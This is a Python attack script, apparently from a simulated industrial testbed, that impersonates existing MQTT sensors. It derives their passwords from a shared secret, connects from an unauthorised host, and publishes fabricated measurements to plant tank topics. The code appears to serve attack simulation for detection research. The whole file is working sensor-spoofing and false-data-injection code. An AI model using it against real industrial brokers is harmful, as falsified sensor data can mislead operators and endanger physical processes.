#!/usr/bin/env python3
"""Intrusive MQTT publication FROM THE ATTACKER CONTAINER.

Uninventoried host (compromised supervision host), authenticated with the account of an existing
sensor; simulated testbed only.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import secrets
import sys
import time
from datetime import datetime, timezone

import paho.mqtt.client as mqtt


def mqtt_client_id(compte: str, default: str) -> str:
    """MQTT client identifier: common `<account>-<4 hex>` dictionary in v3, otherwise the historical identifier."""
    if os.environ.get("MQTT_CLIENT_SUFFIXE", "") == "aleatoire":
        return f"{compte}-{secrets.token_hex(2)}"
    return default


BROKER = os.environ.get("BROKER", "172.30.30.10")
PORT = int(os.environ.get("PORT", "1883"))


def mot_of_passe(secret: str, compte: str) -> str:
    """Same derivation as the broker and the sensor: SHA-256('<secret>:<account>')[:24]."""
    return hashlib.sha256(f"{secret}:{compte}".encode()).hexdigest()[:24]


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def connect(compte: str, secret: str):
    """Opens an authenticated MQTT session with the given account; returns the client, or None if refused or unreachable."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=mqtt_client_id(compte, f"intrus-{os.getpid()}-{compte}"),
                    clean_session=True)
    c.username_pw_set(compte, mot_of_passe(secret, compte))
    etat = {"ok": False}
    c.on_connect = lambda _cl, _ud, _fl, rc, _pr: etat.__setitem__("ok", rc == 0)
    c.connect_async(BROKER, PORT, keepalive=30)
    c.loop_start()
    for _ in range(30):
        if etat["ok"]:
            return c
        time.sleep(0.5)
    c.loop_stop()
    return None


def msg_measure(compte: str, seq: int, grandeur: str, valeur: float) -> str:
    return json.dumps({"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
                       .replace("+00:00", "Z"), "capteur": compte, "seq": seq, grandeur: valeur},
                      separators=(",", ":"))


def cmd_publish(o, secret) -> None:
    """Publishes under the identity of ONE spoofed sensor (distinct client_id: both coexist)."""
    c = connect(o.compte, secret)
    if c is None:
        trace(action="publication_intruse", compte=o.compte, resultat="echec_connexion")
        sys.exit(3)
    sent = 0
    for seq in range(1, o.n + 1):
        r = c.publish(o.sujet, msg_measure(o.compte, seq, o.grandeur, o.valeur), qos=0)
        sent += (r.rc == mqtt.MQTT_ERR_SUCCESS)
        time.sleep(o.periode)
    c.disconnect(); c.loop_stop()
    trace(action="publication_intruse", compte=o.compte, sujet=o.sujet, grandeur=o.grandeur,
          valeur=o.valeur, sent=sent, source="hote_non_autorise", resultat="ok")


def cmd_inject(o, secret) -> None:
    """Injection of fake measurements on SEVERAL sensor topics (fabricated data)."""
    comptes = [x for x in o.comptes.split(",") if x]
    total = 0
    for compte in comptes:
        c = connect(compte, secret)
        if c is None:
            continue
        for seq in range(1, o.n + 1):
            r = c.publish(f"usine/cuve1/{compte}/mesure",
                          msg_measure(compte, seq, o.grandeur, o.valeur), qos=0)
            total += (r.rc == mqtt.MQTT_ERR_SUCCESS)
            time.sleep(o.periode)
        c.disconnect(); c.loop_stop()
    trace(action="injection_mesures", comptes=comptes, grandeur=o.grandeur, valeur=o.valeur,
          sent=total, source="hote_non_autorise", resultat="ok" if total else "echec")


def main() -> None:
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = a.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("publier")
    p.add_argument("--compte", required=True, help="compte de capteur usurpé (ex. capteur-1)")
    p.add_argument("--sujet", required=True, help="sujet MQTT (ex. usine/cuve1/capteur-1/mesure)")
    p.add_argument("--grandeur", default="courant_a")
    p.add_argument("--valeur", type=float, default=0.1)
    p.add_argument("--n", type=int, default=60)
    p.add_argument("--periode", type=float, default=2.0)
    p.set_defaults(f=cmd_publish)
    j = sub.add_parser("injecter")
    j.add_argument("--comptes", required=True, help="comptes de capteurs, séparés par des virgules")
    j.add_argument("--grandeur", default="courant_a")
    j.add_argument("--valeur", type=float, default=0.0)
    j.add_argument("--n", type=int, default=30)
    j.add_argument("--periode", type=float, default=1.0)
    j.set_defaults(f=cmd_inject)
    o = a.parse_args()

    secret = os.environ.get("MQTT_SECRET")
    if not secret:
        trace(action="mqtt", resultat="erreur", detail="MQTT_SECRET manquant")
        sys.exit(2)
    o.f(o, secret)


if __name__ == "__main__":
    main()
